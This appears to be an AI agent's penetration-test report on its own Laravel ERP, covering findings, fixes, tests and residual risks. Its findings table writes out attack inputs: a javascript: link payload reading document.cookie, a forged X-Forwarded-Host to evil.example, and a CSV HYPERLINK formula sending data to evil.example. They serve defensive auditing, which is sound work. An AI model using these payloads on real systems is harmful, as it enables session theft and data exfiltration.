# Security review (2026-12-17)

User request 2026-12-17: attack the system as a penetration tester (OWASP Top 10 2025, API Top 10, CWE Top 25, ASVS L2,
LLM Top 10), fix every weakness at its root and prove each fix with a test that failed before it.

**Rules kept.** Only this code and the local containers. Nothing was sent to the shared Neon database or Render: the
running stack (its scheduler and queue use the shared database) was never started; every attack ran as a Pest test on
the test databases (SQLite in memory, PostgreSQL `sfk_test`) in one-off containers with `DB_URL` empty. Secrets are not
reproduced here. `composer audit` sent only public package names and versions to Packagist.

## 1. Map

| Surface | Entry points | Who |
|---|---|---|
| Staff login | `/login`, `/login/admin` (スーパー管理者), `/login/accounts` (account directory), `/account/switch`, `/account/password` | anonymous → 管理者 / 従業員 / スーパー管理者 |
| Panels (Filament + Livewire) | `/erp`, `/settings`, `/livewire/update` (every page action, upload, property) | signed-in staff; app / record / field rights (`AppResource`, `RecordAccess`, `FieldAccess`) |
| Staff JSON / files | `/messaging/api/*` (≈45 routes), `/messaging/attachments/*`, `/documents/*` (帳票 PDFs), `/core/access-request`, `/core/message-sources`, `/broadcasting/auth`, `/partner-portal/files/*` | signed-in staff |
| 取引先ポータル | `/partner/login`, `/partner/start*` (self-registration), `/partner/*` pages, CSV / PDF, chat + uploads | anonymous → 取引先 accounts (guard `partner`) |
| Session-less | `/core/pulse/*`, `/messaging/pulse/*`, `/partner/pulse/*` (HMAC-signed), theme / portal assets, `/up` | anyone |
| Removed | `/api/settings/status` (S-07) | — |
| Uploads | messenger (strict allowlist + sniffing), portal chat (extension allowlist), Filament `FileUpload` (PDF templates, 見積 / 帳票 PDFs, 作業指示書, 契約書, FAX, CSV import) | staff, 取引先 |
| AI | FAX 受注書 → Claude (`ClaudeFaxOrderReader`): no tools, JSON → form a person checks before 保存 | staff |
| Background | queue (mail), scheduler (notification checks, 売掛 roll, portal notify / prune) | system |
| Secrets | `APP_KEY`, `DB_URL`, `ANTHROPIC_API_KEY`, `SUPER_ADMIN_*`, `REVERB_*` — env only (`render.yaml` `sync: false`) | — |

Trust boundaries: browser ↔ app (Host / X-Forwarded-* through `TRUSTED_PROXIES=*`), staff ↔ 取引先 (two guards, one
side per browser), app ↔ Neon / object storage / mail / Anthropic, uploaded files ↔ browsers (sandboxed responses).

## 2. Findings

Severity: CVSS 3.1 base score as deployed (Render, HTTPS, `TRUSTED_PROXIES=*`).

| ID | Issue (CWE) | Where | Severity | Attack scenario | Fix | Test | Status |
|---|---|---|---|---|---|---|---|
| S-01 | Stored XSS through a script link in the administrators' 通知 (CWE-79, CWE-184) | `Core/Application/Access/AccessRequests.php` (`POST /core/access-request`); every `Notice::url()` | **High** 8.0 (AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N) | Any employee sends 権限を依頼する with `url=javascript://<this host>/%0afetch(…document.cookie…)`. The host check passed (`parse_url` reads the host after `javascript://`), the link was stored as 「画面を開く」 of every administrator's 通知 and runs in their session on click (CSP allows inline script for Livewire) → the employee acts as administrator | Links must be pages: Core `Domain\Web\PageLink` (path or `http(s)://`, no other scheme, no control characters / backslash) in `Notice::url()` for every 通知, and `PageLink::local()` against APP_URL's host in `AccessRequests` | `SecurityHardeningTest` 「never stores a script or data link…」 (4 payloads), 「lets a 通知 link only be a page address…」 (9 cases), 「keeps an access request to a page of this system」 | Fixed |
| S-02 | Host header poisoning of links the system builds (CWE-644, CWE-601) | no host allowlist; `TRUSTED_PROXIES=*` trusts `X-Forwarded-Host`; e.g. `LoginLock::tellAboutUser()` → `UserResource::getUrl()` | **Medium** 6.1 (AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N) | Anonymous: 3 wrong passwords for any employee (names are public, `/login/accounts`) with `X-Forwarded-Host: evil.example` → every administrator gets 「…のログインがロックされました」 whose 「ロックを解除する」 (bell + e-mail) opens evil.example — a phishing page that asks for their password. Same for the 取引先 lock / registration notices; also Livewire's persistent-middleware host advisory | Core `Http\Middleware\TrustHosts` (Laravel's, enforced in tests too): APP_URL's host and subdomains, `TRUSTED_HOSTS`, loopback; `/up` answers on any host (health checks) | 「never builds the unlock link of a locked account from a forged host」, 「still answers the deployment health check on the loopback address」, 「still answers on the address of the system」 | Fixed |
| S-03 | CSV formula injection in staff exports (CWE-1236) | `Core/Application/Export/ListCsvExport.php` (ファイルに書き出す of every app), `MasterData/Application/Partners/PartnerCsvExport.php` | **Medium** 5.4 (AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N) | An employee types `=HYPERLINK("https://evil.example/?"&A1,"詳細")` (or a DDE payload) into any text field; an administrator exports the list and opens it in Excel → data sent out / command prompt. The portal's CSV already escaped, the staff ones did not | One Core `Export\CsvCell::safe()` (leading `'` before = + - @ tab CR unless numeric) in all three writers (portal's private copy removed) | 「writes text that a spreadsheet would run as a formula as plain text in the list CSV」 (9 cases), 「…in the 取引先 CSV too」 | Fixed |
| S-04 | Sessions survive a password change made elsewhere (CWE-613) | staff: only the panels had `AuthenticateSession` — `/messaging/api`, `/documents`, `/portal` did not; 取引先ポータル: none | **Medium** 5.4 (AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:L/A:N, needs a stolen session) | A stolen session cookie keeps reading messages / documents (staff) or the 取引先's invoices and chat after the victim or an administrator changed the password | Laravel `AuthenticateSession` on the whole `web` group for the staff guard (Core `AuthenticateStaffSession`); `AuthenticatePartner` keeps the account id + a keyed hash of its password in the session and signs out on mismatch, `rememberPassword()` after sign-in / own change | `SecurityHardeningTest` 「signs out the other sessions…」, `PartnerSessionSecurityTest` (3 tests, also that the changing device stays signed in) | Fixed |
| S-05 | Session cookie without `Secure` unless `SESSION_SECURE_COOKIE` is set (CWE-614) | `config/session.php`; `.env.production` / AWS example lacked it (Render sets it) | **Low** 3.7 | On an HTTPS deployment without the variable, the session (and `DeviceAccounts`) cookie is also sent over plain HTTP → readable by a network attacker | Default `Secure` when APP_URL is https; the variable still overrides | 「sends the session cookie only over HTTPS when the system runs on HTTPS…」 (3 cases) | Fixed |
| S-06 | Distributed password guessing on スーパー管理者 (CWE-307) | `LoginController::storeAdmin()` — throttled only per address + IP; スーパー管理者 are never locked | **Medium** 5.9 (AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N) | Guessing spread over many IPs had no limit on the most powerful account | Per-account limit across all IPs: 20 wrong tries per 15 minutes, then a wait (never a lock) | 「slows down スーパー管理者 password guessing that comes from many addresses」 | Fixed |
| S-07 | Unused public endpoint disclosing module and version (CWE-200, dead code) | `modules/Settings/routes/api.php` → `GET /api/settings/status` | **Low** 3.1 | Anonymous fingerprinting; scaffold left over, used only by its own test | Route file removed (module cache rebuilt) | `SettingsModuleTest` 「has no public status endpoint」 | Fixed |
| S-08 | Vulnerable dependencies (CWE-1395) | `composer.lock` — see §4 | **Critical** for this app (Filament "mounted action authorization can be bypassed"; Symfony multipart → any server file as an upload) | Actions hidden / not allowed for a user could be called; crafted uploads read server files | `composer update` of the affected packages within the existing constraints | full suites (§5) + `composer audit` clean | Fixed |
| S-09 | Anyone can lock every employee out (CWE-645) + public employee directory (CWE-203) | `/login/accounts` lists every account (`known`/empty `q` return all); 3 wrong passwords lock until an administrator unlocks | **Medium** 6.5 (AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H) | ~150 requests from a few IPs lock all ~50 employees out until administrators unlock each | User decision 2026-12-17: the lock of a 管理者 / 従業員 runs out after 15 minutes (`LoginLock::USER_LOCK_MINUTES`); administrators may still lift it sooner; the count starts again after it. The account list stays public (account-selection login, 2026-12-03); 取引先 locks unchanged | `LoginTest` 「lifts the lock of an employee by itself after 15 minutes…」, 「clears a lock that ran out at the next sign-in…」, `PartnerSessionSecurityTest` 「keeps a 取引先 account locked…」 | Fixed (residual R-1) |

## 3. Attack classes

| Class | Result |
|---|---|
| SQL / NoSQL injection | Passed — Eloquent bindings throughout; every raw fragment is a constant or a whitelisted sort direction; 絞り込む fields are looked up in the app's own field list |
| OS command, code / eval, deserialization | Passed — no `exec`/`eval`/`unserialize` on input; DataCache stores plain values |
| LDAP, XXE, template injection | N/A — no LDAP / XML parsing; Blade only with compiled templates |
| CRLF / header / log injection | Passed — file names through `HeaderUtils::makeDisposition` with ASCII fallbacks; S-01 refuses control characters in links |
| XSS stored / reflected / DOM | **Fixed S-01**; otherwise passed — `{!! !!}` only on escaped / sanitized HTML (tiptap filters link schemes), `UserPopup` escapes, messenger escapes before linkifying (http/https only) |
| CSRF | Passed — web group CSRF; session-less pulse POST is HMAC-signed per user / conversation |
| Clickjacking | Passed — `X-Frame-Options: SAMEORIGIN`, `frame-ancestors 'self'` |
| Open redirect | Passed — portal intended URL is its own key; notification links local only; **S-02** fixed the host part |
| CORS | Passed — no CORS headers (same-origin only) |
| Prototype pollution | Passed — no deep merges of untrusted JSON in the scripts |
| IDOR / tenant isolation | Passed — portal reads narrowed to the signed-in 取引先 (404), messenger `MessagingAccess` on every id, 帳票 through the app's query + `canView`, print jobs bound to their user, Livewire ids `#[Locked]` or re-checked |
| Privilege escalation / function-level checks | Passed (after S-01, S-08) — admin pages re-check on Livewire calls (`abort_unless(canAccess)`), アプリ管理 via `AppAccess::manages()` |
| Mass assignment | Passed — models use `$fillable`; portal account update sets one flag |
| Over-exposed fields | Passed — login directory exposes only ID / name / reading / code (by design, see S-09) |
| Path traversal | Passed — upload paths are generated (ULID / UUID), state asset route constrained by regex, Flysystem traversal guard |
| Brute force / credential stuffing | Lock 3 (staff) / 5 (portal) + throttles; **S-06** fixed スーパー管理者 |
| User enumeration | Portal login and registration answer alike (phantom counts, dummy hash); staff directory public by design (S-09) |
| MFA / reset bypass | N/A — no MFA, no self-service reset (administrators reset) |
| Session fixation / expiry | Passed — regenerate on every sign-in; **S-04**, **S-05** fixed |
| JWT / OAuth | N/A |
| SSRF | Passed — no outgoing request built from input (Anthropic endpoint fixed in the SDK) |
| Malicious uploads | Passed — messenger: allowlist + content sniffing + forced type; portal: extension allowlist, inline only for raster images / PDF, `sandbox` CSP; Filament uploads served by Laravel with `sandbox` CSP (residual R-4) |
| Request smuggling, cache poisoning | N/A in the app (nginx / platform); private responses `no-store`; S-02 removes host-based poisoning |
| Race conditions / double-spend | Passed — registration in a transaction with `lockForUpdate`, lock counters as single UPDATEs, document numbers from locked sequences |
| Negative / huge values, skipped steps, replay | Passed — forecast amount capped, registration state server-side with expiry, e-mail code HMAC + tries + expiry |
| Hardcoded keys, weak hashing, randomness | Passed — bcrypt (12), HMAC-SHA256 with APP_KEY, `Str::random` / `random_int`; history scan: no secret ever committed (two placeholder URLs only) |
| Secrets / PII in logs and URLs | Passed — pulse URLs carry HMACs, not tokens; no passwords logged |
| Default credentials, debug, verbose errors | Passed — super admin from env, `APP_DEBUG=false` in Render / `.env.production`, errors as Japanese pages with a 参照番号, no stack traces |
| Security headers | Passed — CSP (with `unsafe-inline`/`unsafe-eval`, R-2), HSTS, nosniff, Referrer-Policy, Permissions-Policy, COOP |
| Exposed .git / .env / admin | Passed — web root is `public/`; `.dockerignore` keeps `.env*`, `.git`, data out of the image |
| IaC / CI | Passed — least-privilege S3 policy, OIDC trust limited to `main`, PHP as `www-data`, compose binds dev ports to 127.0.0.1 (R-6) |
| Vulnerable / unpinned dependencies | **S-08** |
| Rate limits, ReDoS, unbounded queries / uploads | Passed — throttles on every write / login / export, upload size caps, list page sizes capped (20–300), no user-built regex |
| Zip bombs | N/A — no archive is unpacked from input |
| AI: prompt injection, tools, leaks | Passed — a FAX can only change the values shown in the form a person checks before 保存; no tools, no secrets in the prompt; output escaped in the preview |
| Native code | N/A — PHP / JS only |

## 4. Dependencies

`composer audit` before: **104 advisories in 24 packages** (10 high, 54 medium, 17 low, 23 unrated), among them
filament/* 5.9.0 (mounted action authorization bypass, RichEditor XSS and attachment authorization), laravel/framework
13.42.0, livewire/livewire 4.4.8 (host bypass of persistent middleware), symfony/http-foundation 8.1.11 (multipart:
any server file as an upload), symfony/routing / mime / mailer / html-sanitizer / http-kernel, guzzlehttp/guzzle 8.5.0,
league/commonmark, league/csv, nesbot/carbon, nette/php-generator, setasign/fpdi, vlucas/phpdotenv, laravel/pint.

`composer update 'filament/*' laravel/framework livewire/livewire 'symfony/*' guzzlehttp/guzzle league/commonmark
league/csv nesbot/carbon nette/php-generator setasign/fpdi vlucas/phpdotenv laravel/pint --with-dependencies`, within the
constraints of `composer.json` (unchanged): Filament 5.12.6, Laravel 13.48.0, Livewire 4.4.13, Symfony 8.2.2, Guzzle
8.8.1, … One new package, `symfony/polyfill-deepclone` (MIT, THIRD_PARTY_NOTICES.md). `composer audit` after: **no
advisories**. No `package.json` (no npm dependencies).

What the update changed in the system, fixed with it:

- Filament now writes table cells in PHP, not in a Blade view: `Core\Filament\Tables\RecordLink` (no hover prefetch per
  cell, docs/performance.md) moved from a Blade precompiler to a `Table` subclass bound in the container
  (`RecordLinkTable`).
- Filament ships the `.fi-input-wrp` rule without `:not(:has())` itself: dropped from `FilamentStylesheet::PATCHES`.
- Filament reads a delete action's record again after the delete: `AppViewRecord::confirmDeleteAction()` allows null.
- Filament refuses to mount a dashboard card the user may not see (403): `DashboardTest` mounts each card as a user it
  is for — the right behaviour, part of the authorization fix.

## 5. Proof

| Step | Result |
|---|---|
| Baseline, before any change (SQLite) | 921 passed, 1 skipped, 1 failed (the status-endpoint test, already rewritten for S-07) |
| Attack tests before the fixes (`SecurityHardeningTest`, `PartnerSessionSecurityTest`, `SettingsModuleTest`) | every attack test failed (the attacks worked); the tests that guard normal use passed |
| Same tests after the fixes | 42 passed (106 assertions) |
| Full suite, SQLite (after fixes + dependency update) | **957 passed**, 1 skipped (as before), 0 failed |
| Full suite, PostgreSQL `sfk_test` | **958 passed**, 0 failed (one test first hit a race with the dev container's file watcher rebuilding the module cache mid-run; passes on rerun) |
| Pint / PHPStan (Larastan L6) | clean / no errors |
| `composer audit` | 104 advisories → **none** |
| Secrets (working tree + full git history) | no key, token or password ever committed; two placeholder database URLs in examples / docs |
| IaC / container (`docker/`, `render.yaml`, `.github/`) | no secret in config, `sync: false` for secrets, non-root PHP, `.env*` kept out of the image; R-6 |

Open findings by severity:

| | Critical | High | Medium | Low |
|---|---|---|---|---|
| Before | 1 (S-08) | 1 (S-01) | 5 (S-02, S-03, S-04, S-06, S-09) | 2 (S-05, S-07) |
| After | 0 | 0 | 0 | 0 |

Attacks that are not stopped are not all seen: locks notify administrators, but refused hosts, 403s and failed logins
below the lock are only in the log (R-3).

## 6. Residual risks

- **R-1 (S-09)** the lock is now 15 minutes, but someone who repeats 3 wrong passwords per account every 15 minutes
  (about 150 requests for ~50 employees, from one address within the route's 20 per minute) can still keep accounts
  locked; each lock notifies the administrators. Further options: count wrong passwords per account *and* address, or
  hide the account list from browsers that never signed in.
- **R-2** CSP allows `'unsafe-inline'` and `'unsafe-eval'` (Livewire / Alpine): any future XSS runs; nonces would need
  Livewire's CSP build. **Partly fixed 2026-12-18**: `script-src 'self' 'nonce-…' 'unsafe-eval'` — inline scripts run
  only with the response's nonce (Core `CspNonce`: a fresh value per response, set by `SecurityHeaders`; a Blade
  precompiler gives it to every `<script>` written in a template, Livewire and Filament read it from Laravel's Vite);
  the error pages' inline `onclick`s became one listener; `ContentSecurityPolicyTest` checks the login, portal,
  dashboard, app list, record, edit, account switch and error pages. An injected `<script>` or `onclick="…"` no longer
  runs. Left (decided 2026-12-18): `'unsafe-eval'` — Alpine evaluates every `x-on` / `wire:` expression with it, and
  Filament's own views have ~80 the CSP build of Alpine cannot parse (arrow functions, template strings, `?.`), ours
  ~160; dropping it means patched copies of Filament views on every upgrade. HTML injected into an Alpine attribute
  would still run; Blade escaping keeps data out of attributes. `style-src 'unsafe-inline'` stays (Filament draws with
  style attributes). Laravel's debug error page (`APP_DEBUG=true`, never in production) loses its script.
- **R-3** No security event monitoring: locks notify administrators, but failed logins below the lock, refused hosts
  and 403s are not collected or alerted on.
- **R-4** Filament uploads of 作業指示書 / 契約書 accept any file type (served sandboxed, as downloads).
- **R-5** Pulse signatures never expire (they reveal only counters / version stamps).
- **R-6** GitHub Actions pinned to tags, not commit SHAs; `ses:SendEmail` on `Resource: *`.
- **R-7** Partner self-registration rests on 取引先コード + 請求書番号 + 金額: guessable by someone who saw one invoice
  (by design, PP-14; 3 tries per 取引先, 20 per IP / hour).

---

# Second pass — authorization, business logic and logging (2026-12-17)

User request 2026-12-17 (a second, wider brief): the whole ERP again, with the weight on server-side authorization of
every Filament / Livewire action, IDOR, financial data, business-logic integrity, uploads and security logging. Same
rules as above: code and local test databases only, synthetic data, nothing sent to Neon or Render.

## Executive summary

The access model holds where it matters most. Every record screen, inline edit, delete, export, 再利用 and comment
path re-reads the record through the app's own query (`getEloquentQuery()` with レコードのアクセス権) and asks
`canView / canEdit / canDelete` again on the server; forged row keys, forged Livewire calls and forged dashboard filters
were refused in tests. Two real problems were found and fixed: an approved 申請 could be rewritten by its 申請者
(SEC-001), and the staff side kept no security log, so a deleted sales or invoice record left no trace of who deleted it
(SEC-002). One business rule needs a decision (SEC-003). The system is not "secure" by this review — see the
remaining risks.

## Vulnerability summary

| ID | Vulnerability | Severity | Status |
|---|---|---|---|
| SEC-001 | Approved 申請 editable / deletable by its 申請者 — approval bypass (CWE-840, CWE-285) | High | Fixed |
| SEC-002 | No security event log on the staff side; deletion removes the record's 変更履歴 (CWE-778) | Medium | Fixed |
| SEC-003 | A 日報 can be filed under another employee's name (CWE-639, business logic) | Medium | Fixed (user decision (a)) |
| SEC-004 | 取引先 contract files and 作業指示書 accept any file type (CWE-434) | Low | Accepted risk (R-4) |
| SEC-005 | No MFA; password rule 8+ letters and numbers, no breached-password check (CWE-308, CWE-521) | Informational | Recommendation |

## Detailed findings

### SEC-001 — Approved 申請 can be changed after approval (High, fixed)

- **Where:** `modules/HumanResources/Filament/Resources/LeaveRequests/LeaveRequestResource.php` `mayChange()`.
- **Root cause:** edit and delete rights asked only "app administrator or owner", never the status. The workflow
  (`LeaveRequestWorkflow`) guards the status itself, but not the content after the decision.
- **Impact:** an employee gets one day of 有給休暇 approved, then edits the dates / 申請分類 to five days — the record still
  shows 承認済 with the manager as 承認者; the 行先掲示板 and attendance figures follow the edited record. Deleting an
  approved request also removed its trace.
- **Preconditions:** a signed-in employee with 編集 on 16. 申請管理 (the normal case) and an approved request of theirs.
- **Reproduction (synthetic):** `HrScreensTest` 「keeps an approved request as it was approved…」 — before the fix
  `canEdit()` returned true (failed at line 661); edit page, inline edit and Livewire calls were open.
- **Fix:** once 承認済, only the app's administrators (`AppAccess::manages`) change or delete it; 申請前 and 第一申請中
  are unchanged (the 承認者 sees the latest content when deciding). **Workflow impact:** an employee who must change an
  approved request asks an administrator (or files a new one).
- **Test:** the same test now passes: edit page 403, forged inline edit saves nothing, owner may still change a pending
  request, administrators may change an approved one.

### SEC-002 — No security log (Medium, fixed)

- **Where:** staff side as a whole. The 取引先ポータル (`partner_access_logs`) and 社内メッセージ (`messaging_audit_logs`)
  had logs; sign-ins, wrong passwords, locks, password and rights changes, permission changes, deletions and exports
  of the staff side left nothing. Deleting a record cascades its 変更履歴 (by design), so nothing showed who deleted it.
- **Impact:** a wrongly deleted 売上 / 請求書, a quietly raised 財務分析を表示 or ユーザー種別, or password guessing could
  not be investigated afterwards.
- **Fix:** Core `Application\Audit\SecurityLog` → log channel `security` (stderr by default, own level `info`, so
  `LOG_LEVEL=warning` keeps it; `LOG_SECURITY_STREAM` / `LOG_SECURITY_LEVEL`). Events: `auth.login` / `auth.logout`
  (every guard), `auth.failed` (employee, unknown ログインID, スーパー管理者, 取引先 incl. unknown / stopped), `auth.locked`,
  `auth.unlocked`, `user.created` / `user.deleted` / `user.password_changed` / `user.rights_changed` (ユーザー種別, 在籍状況,
  財務分析, 範囲, マネージャー, e-mail — field names only), `app.permission_changed` (app, space, field and record rights),
  `record.deleted` (every `RecordDeletion` and the 製袋予定表 board), `data.exported` (CSV, 帳票). Each line carries the
  actor, the address and the request's 参照番号; never a password, token, e-mail address or field value; a log that
  cannot be written never fails the request.
- **Test:** `SecurityLogTest` (4 tests): the events in order for a lock / unlock / sign-in, no password or e-mail in the
  log, super admin failures, who changed a password / rights / permission, deleted and exported, and that a broken log
  does not stop a delete.

### SEC-003 — 日報 under another employee's name (Medium, fixed — option (a), user 2026-12-17)

- **Where:** `QuickDailyReport` (and the edit page): 作業者 (`user_id`) lists every active user and is validated only as
  an existing user.
- **Impact:** any employee may file hours under a colleague's name; those hours feed the colleague's 勤務時間 / 収入 on
  their dashboard and the 日報分析. The filer cannot see the report afterwards (レコードのアクセス権: own reports only), and
  the colleague may not notice it. The 変更履歴 records who created it.
- **Options offered:** (a) 作業者 fixed to oneself for users without 財務分析を表示 / app administration; (b) フィールドの
  アクセス権 for 作業者; (c) notify the named 作業者. **The user chose (a).**
- **Fix:** Production `Application\DailyReports\WorkerChoice`: only the app's administrators (`AppAccess::manages`, i.e.
  管理者 and アプリ管理 of 08) and users with 財務分析を表示 name anyone. The quick entry no longer asks 作業者 of the others
  (it is the signed-in user), the edit page shows it disabled (not saved), and `DailyReport::saving` refuses any other
  way of saving a report for someone else (imports and commands without a signed-in user are not limited).
  **Workflow impact:** a 班長 without those rights can no longer file for the crew; an administrator can give them
  アプリ管理 of 08 or 財務分析を表示.
- **Test:** `ProductionScreensTest` 「files a 日報 only for oneself…」 — forged 作業者 in the quick entry and on the edit
  page not saved, a direct save refused, anyone allowed with 財務分析を表示 / as administrator. Failed with the rule
  switched off (`editable('user_id')` true), passes with it.

### SEC-004 — Any file type for contracts / 作業指示書 (Low, accepted)

Private disk, downloads only through Filament's expiring signed links (object storage on another origin; locally
Laravel serves them with `sandbox` CSP). Restricting types could reject files people use today (Excel, Word, scans);
kept as R-4.

### SEC-005 — Authentication strength (Informational)

No MFA for anyone, including スーパー管理者; passwords need 8 characters with letters and numbers; no breached-password
check (`Password::uncompromised()` would send hash prefixes to an outside service — not done without the user's OK).
Recommended first: MFA (TOTP) for スーパー管理者 and 管理者.

## What was attacked and held (no change needed)

| Area | Attack | Result | Proof |
|---|---|---|---|
| IDOR / BOLA | colleague's 日報 by URL (view, edit), forged inline-edit row key, forged Livewire `mountAction('delete')` with their key — as an employee **with** app-level 編集 / 削除 | refused (404, nothing changed) | `ProductionScreensTest` 「shows employees only their own reports…」 (extended) |
| Financial data | 個人のみ user posts `pageFilters.scope = overall` straight to a money card | own figures only (the card asks the user) | `DashboardTest` (extended) |
| Livewire direct calls | 75 public write methods reviewed: settings pages, 一覧 / 帳票 settings, spaces, app order, calendar, forecasts, board, quick entries, comments | each re-checks rights on the server (`abort_unless`, `canCreate/canEdit/canDelete`, owner-scoped queries) | code review; existing tests per page |
| Workflow | approve own 申請, pick a non-manager or oneself as 承認者, set status by form | refused (`canRun`, `approverOptions`, status only through the workflow) | `HrScreensTest` |
| Privilege escalation | admin makes a スーパー管理者; employee raises own rights via プロフィール | refused (`manageableTypes()`, super admin only from env; profile saves an allowlist per section, password change needs the current one) | code review; `UserManagementTest` |
| Mass assignment | extra keys in forms / inline data | only schema fields / validated inline fields saved; no unguarded model | code review |
| Exports | CSV / 帳票 of hidden records or fields | list query + `hiddenFields()`; checked rows via the table query; print jobs re-check `canView` | code review; `DocumentOutputTest` |
| 再利用 | `?duplicate=<id>` of a record one may not see | empty form (`getEloquentQuery` + `canView`) | code review |
| Money integrity | forged `subtotal` / `billed_total` | read-only entries; `Invoice::saving` derives totals | code review |
| Files | public URLs of private documents | no public disk or `storage:link`; private disk; signed expiring links | code review |

## Testing results (second pass)

Commands, all in one-off containers with `DB_URL` empty: `php vendor/bin/pest --parallel` (SQLite),
`php vendor/bin/pest -c phpunit.pgsql.xml --parallel` (PostgreSQL `sfk_test`), `vendor/bin/pint --test`,
`php -d memory_limit=2G vendor/bin/phpstan analyse`, `composer audit`. Semgrep / OWASP ZAP were not installed (the
brief asks not to add tools for their own sake); no `package.json`, so no `npm audit`.

| Check | Result |
|---|---|
| SEC-001 test before the fix | failed (`canEdit()` true for an approved request) |
| Full suite, SQLite | **965 passed**, 1 skipped (as before), 0 failed |
| Full suite, PostgreSQL | **966 passed**, 0 failed (`--processes=4`: with 8 processes the local PostgreSQL container ran out of lock memory, `SQLSTATE[53200]`, an environment limit) |
| Pint / PHPStan | clean / no errors (PHPStan first caught an out-of-scope variable in the board's new log line; fixed before the final run) |
| `composer audit` | no advisories |

## Remaining risks

- R-1 (repeat locks every 15 minutes), R-2 (CSP `unsafe-eval`; `unsafe-inline` for scripts gone 2026-12-18), R-4, R-5, R-6,
  R-7 from the first pass.
- The security log has no alerting and its retention is the platform's log retention (Render: short); nothing reads it
  automatically.
- Livewire page access (`canAccess`) is checked when a page is mounted; a user whose rights are removed keeps an open
  page's read-only views until it reloads (writes re-check).
- Not tested: the live Render / Neon configuration, PostgreSQL roles and backups (no access, by the rules), browser
  behaviour (no DAST run), the Anthropic integration beyond code review.

## Recommended next steps

1. MFA for スーパー管理者 / 管理者.
2. Ship the `security` log to a store with retention and alerts (e.g. 10+ `auth.failed` per minute, any
   `user.rights_changed` to admin, bulk `record.deleted`).
3. A least-privilege PostgreSQL role for the app (no `CREATE` on the schema at runtime; migrations with a separate role).
4. ~~Livewire / Alpine CSP build with nonces to drop `unsafe-inline` / `unsafe-eval`.~~ Nonces done 2026-12-18
   (`unsafe-inline` gone from `script-src`); `unsafe-eval` kept, see R-2.
5. Count wrong passwords per account and address (R-1).
